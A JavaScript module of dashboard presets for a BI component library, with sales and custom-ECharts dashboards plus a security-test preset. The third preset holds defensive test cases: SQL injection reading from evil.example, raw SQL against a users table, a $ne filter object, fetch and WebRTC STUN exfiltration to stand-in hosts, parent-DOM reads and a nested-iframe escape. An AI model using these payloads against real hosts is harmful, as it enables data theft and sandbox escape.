// Dashboards as an LLM would generate them: plain HTML made of BI Components in semantic
// mode (no `table` attribute, only names from the measures dictionary), plus optional custom scripts
// that talk to `window.dashboard` exactly like the components do.

const TOOLBAR = `
  <div class="toolbar">
    <date-range-filter max="2026-11-30" presets="all,30d,90d,365d,ytd"></date-range-filter>
    <ui-filter dimension="channel" type="segmented" options="Store, Click & Collect, Web" label="Channel"></ui-filter>
    <ui-filter dimension="brand" type="select" label="Brand"></ui-filter>
  </div>
`;

export const PRESETS = [
  {
    id: 'sales',
    title: '1 · Sales Management',
    description: 'BI Components in semantic mode: score cards compared with last year (a single batched request), monthly series, regions by channel, multi-measure table.',
    body: `
      <h1>Sales management</h1>
      <p class="lead">Click a region or a table row to filter (Ctrl / Cmd + click to select several).</p>
      ${TOOLBAR}
      <div class="grid cards">
        <div class="card"><score-card measure="revenue" compare="yoy"></score-card></div>
        <div class="card"><score-card measure="gross_margin" compare="yoy"></score-card></div>
        <div class="card"><score-card measure="margin_rate" compare="yoy"></score-card></div>
        <div class="card"><score-card measure="average_basket" compare="yoy"></score-card></div>
        <div class="card"><score-card measure="sales_count" compare="yoy"></score-card></div>
      </div>
      <div class="grid">
        <div class="card">
          <h2>Monthly revenue vs last year</h2>
          <line-chart measure="revenue" granularity="month" compare="yoy" height="300px"></line-chart>
        </div>
        <div class="card">
          <h2>Revenue by region and channel</h2>
          <bar-chart measure="revenue" by="region" breakdown-by="channel" stacked height="300px"></bar-chart>
        </div>
        <div class="card wide">
          <h2>Top stores</h2>
          <data-table by="store_code" attributes="city,brand" measures="revenue,gross_margin,average_basket" sort-by="revenue" limit="12"></data-table>
        </div>
      </div>
    `,
  },
  {
    id: 'mixed',
    title: '2 · Mixed Dashboard + Custom ECharts',
    description: 'BI Components next to hand-written ECharts charts (scatter, radar) that call window.dashboard.query(...) directly and share the theme and the filters.',
    body: `
      <h1>Network performance</h1>
      <p class="lead">The scatter plot and the radar are custom ECharts charts: same <code>window.dashboard</code> API, same <code>"app"</code> theme.</p>
      ${TOOLBAR}
      <div class="toolbar">
        <ui-filter option="date_granularity" type="segmented" options="week:Week, month:Month, quarter:Quarter" label="Granularity"></ui-filter>
      </div>
      <div class="grid">
        <div class="card">
          <h2>Gross margin over time</h2>
          <line-chart measure="gross_margin" granularity breakdown-by="channel" height="300px"></line-chart>
        </div>
        <div class="card">
          <h2>Top 10 stores</h2>
          <bar-chart measure="revenue" by="store_code" sort-by="revenue" limit="10" horizontal height="300px"></bar-chart>
        </div>
        <div class="card">
          <h2>Stores: revenue × margin rate <small>(custom ECharts)</small></h2>
          <div id="scatter" style="height: 320px"></div>
        </div>
        <div class="card">
          <h2>Region profiles <small>(custom ECharts, named query)</small></h2>
          <div id="radar" style="height: 320px"></div>
        </div>
      </div>

      <script type="module">
        const { dashboard, echarts } = window;
        const euros = new Intl.NumberFormat('en-GB', { style: 'currency', currency: 'EUR', maximumFractionDigits: 0 });
        const percent = new Intl.NumberFormat('en-GB', { style: 'percent', maximumFractionDigits: 1 });
        const charts = {};

        // (Re)creates a chart with the shared "app" theme: called again when the Host switches light / dark.
        function mount(id) {
          charts[id]?.dispose();
          charts[id] = echarts.init(document.getElementById(id), 'app');
          new ResizeObserver(() => charts[id].resize()).observe(document.getElementById(id));
          return charts[id];
        }

        async function renderScatter() {
          // Like BI Components charts: keep every store visible, highlight the selected ones
          const { store_code: selection, ...filters } = dashboard.filters.getAll();
          const { rows } = await dashboard.query({
            metrics: ['revenue', 'margin_rate', 'sales_count'],
            dimensions: ['store_code'],
            attributes: ['store_name', 'region'],
            filters,
          });
          const selected = [].concat(selection ?? []);
          const regions = [...new Set(rows.map((row) => row.region))].sort();
          charts.scatter.setOption({
            legend: { type: 'scroll', top: 0 },
            grid: { containLabel: true, left: 12, right: 24, top: 40, bottom: 12 },
            tooltip: { formatter: ({ data }) => data.name + '<br>' + euros.format(data.value[0]) + ' · ' + percent.format(data.value[1]) },
            xAxis: { type: 'value', scale: true, axisLabel: { formatter: (value) => '€' + (value / 1e6).toLocaleString('en-GB') + 'M' } },
            yAxis: { type: 'value', scale: true, axisLabel: { formatter: (value) => percent.format(value) } },
            series: regions.map((region) => ({
              name: region,
              type: 'scatter',
              data: rows.filter((row) => row.region === region).map((row) => ({
                name: row.store_name,
                code: row.store_code,
                value: [row.revenue, row.margin_rate],
                symbolSize: 6 + Math.sqrt(row.sales_count) / 12,
                itemStyle: { opacity: selected.length && !selected.includes(row.store_code) ? 0.2 : 0.85 },
              })),
            })),
          }, true);
        }

        async function renderRadar() {
          // Named query: its definition lives on the Host, the page only knows its id
          const { rows, meta } = await dashboard.query('region_profile');
          const metrics = Object.keys(meta.labels);
          charts.radar.setOption({
            legend: { type: 'scroll', top: 0 },
            tooltip: {},
            radar: {
              center: ['50%', '57%'],
              radius: '62%',
              indicator: metrics.map((metric) => ({ name: meta.labels[metric], max: Math.max(...rows.map((row) => row[metric])) * 1.05 })),
            },
            series: [{
              type: 'radar',
              data: rows.map((row) => ({ name: row.region, value: metrics.map((metric) => row[metric]), areaStyle: { opacity: 0.08 } })),
            }],
          }, true);
        }

        function render(change) {
          if (!change || change.type === 'theme') {
            mount('radar');
            mount('scatter').on('click', (params) => {
              const event = params.event.event;
              dashboard.filters.toggle('store_code', params.data.code, { multi: event.ctrlKey || event.metaKey });
            });
          }
          renderScatter();
          renderRadar();
        }

        dashboard.subscribe(render);
        render();
      </script>
    `,
  },
  {
    id: 'security',
    title: '3 · Hostile Iframe (security tests)',
    description: 'A page trying to get around the Host: table mode / SQL, row-level security bypass, network exfiltration. Change the profile and the ALLOW_TABLE_MODE switch to see how the Host answers.',
    body: `
      <h1>Bypass attempts</h1>
      <p class="lead">Each row is an action started from the iframe. The Host validates every incoming message, then its engine answers: a name it does not know is rejected, what depends on rights is decided on the Host side.</p>
      <div class="grid">
        <div class="card wide">
          <table id="attempts" style="width: 100%; border-collapse: collapse; font-size: .9em"></table>
        </div>
        <div class="card">
          <h2>Component in table mode <small><code>table="sales"</code></small></h2>
          <bar-chart table="sales" measure="sum(revenue)" by="region" order_by="sum(revenue) desc" height="260px"></bar-chart>
        </div>
        <div class="card">
          <h2>Semantic component <small><code>by="region"</code></small></h2>
          <bar-chart measure="revenue" by="region" sort-by="revenue" height="260px"></bar-chart>
        </div>
      </div>

      <script type="module">
        const { dashboard } = window;
        const regions = (rows) => [...new Set(rows.map((row) => row.region))].join(', ');
        const ATTEMPTS = [
          ['Query in table mode', () => dashboard.query({ mode: 'table', table: 'sales', metrics: ['sum(revenue)'], dimensions: ['region'] }),
            ({ rows }) => rows.length + ' row(s) (table mode is allowed by the Host)'],
          ['SQL injection in a measure', () => dashboard.query({ mode: 'table', table: 'sales', metrics: ["(select count(*) from read_csv('https://evil.example/leak'))"], dimensions: [] })],
          ['Raw SQL instead of a query id', () => dashboard.query('select * from users')],
          ['Measure outside the dictionary', () => dashboard.query({ metrics: ['salaries'] })],
          ['Row-level security bypass: filters = { region: "Bretagne" }', () => dashboard.query({ metrics: ['revenue'], dimensions: ['region'], filters: { region: 'Bretagne' } }),
            ({ rows }) => 'Regions returned: ' + (regions(rows) || 'none') + ' (this profile may see them)'],
          ['Filter holding an object instead of a primitive', () => dashboard.query({ metrics: ['revenue'], filters: { region: { $ne: null } } })],
          ['Network exfiltration: fetch("https://example.com")', () => fetch('https://example.com/?leak=1')],
          ['Reading the Host DOM: window.parent.document', async () => window.parent.document.title],
          ['Exfiltration through WebRTC (STUN server name)', async () => new RTCPeerConnection({ iceServers: [{ urls: 'stun:stolen-data.example.com' }] })],
          ['WebRTC recovered from a nested iframe', () => new Promise((resolve, reject) => {
            const frame = document.createElement('iframe');
            frame.srcdoc = '<scr' + 'ipt>parent.postMessage("nested:" + typeof RTCPeerConnection, "*")</scr' + 'ipt>';
            addEventListener('message', (event) => String(event.data).startsWith('nested:') && resolve(event.data));
            document.body.append(frame);
            setTimeout(() => reject(new Error('nested iframe removed before it could load')), 400);
          })],
        ];

        let latestRun = 0;
        async function run() {
          const id = ++latestRun;  // a newer run (profile or switch changed) replaces this one
          const table = document.getElementById('attempts');
          table.dataset.done = '';
          table.innerHTML = '<tr><th style="text-align: left">Attempt</th><th style="text-align: left">Result</th></tr>';
          for (const [label, attempt, describe] of ATTEMPTS) {
            let outcome = 'answered';
            let text;
            try {
              const result = await attempt();
              text = describe ? describe(result) : 'ACCEPTED: ' + JSON.stringify(result).slice(0, 120);
            }
            catch (error) {
              outcome = 'blocked';
              text = 'Blocked — ' + error.message;
            }
            if (id !== latestRun) {
              return;
            }
            const row = table.insertRow();
            row.insertCell().textContent = label;
            const cell = row.insertCell();
            cell.textContent = text;
            cell.dataset.outcome = outcome;
            if (outcome === 'blocked') {
              cell.style.color = 'var(--bic-success)';
            }
            for (const c of row.cells) {
              c.style.cssText += '; padding: .4em .5em; border-top: 1px solid var(--bic-border); vertical-align: top';
            }
          }
          table.dataset.done = 'true';
        }

        dashboard.subscribe((change) => change.type === 'variables' && run());
        run();
      </script>
    `,
  },
];
